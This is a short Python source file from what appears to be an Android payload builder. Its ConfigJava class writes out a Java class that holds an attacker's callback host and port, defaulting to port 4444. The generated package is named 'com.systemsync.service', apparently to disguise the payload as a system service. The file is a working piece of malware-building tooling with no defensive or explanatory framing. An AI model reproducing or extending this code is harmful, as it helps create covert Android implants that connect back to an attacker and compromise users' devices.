class ConfigJava:
    """Generate the config java for the android payload."""

    def generate(self, lhost, lport=4444, package_name="com.systemsync.service"):
        """Generate config java."""
        config_java = [
            f"package {package_name};",
            "public final class Config {",
            f'    private static final String ENDPOINT = "{lhost}:{lport}";',
            "    private Config() { }",
            "    static String host() {",
            "        int split = ENDPOINT.indexOf(':');",
            "        return (split < 0 ? ENDPOINT : ENDPOINT.substring(0, split)).trim();",
            "    }",
            "    static int port() {",
            "        int split = ENDPOINT.indexOf(':');",
            '        String raw = (split < 0 ? "4444" : ENDPOINT.substring(split + 1)).trim();',
            "        try {",
            "            return Integer.parseInt(raw);",
            "        } catch (NumberFormatException e) {",
            "            return 4444;",
            "        }",
            "    }",
            "}",
        ]
        return "\n".join(config_java)

    def __repr__(self) -> str:
        """Return a generic string representation of the instance."""
        return f"<{type(self).__name__} object at {hex(id(self))}>"
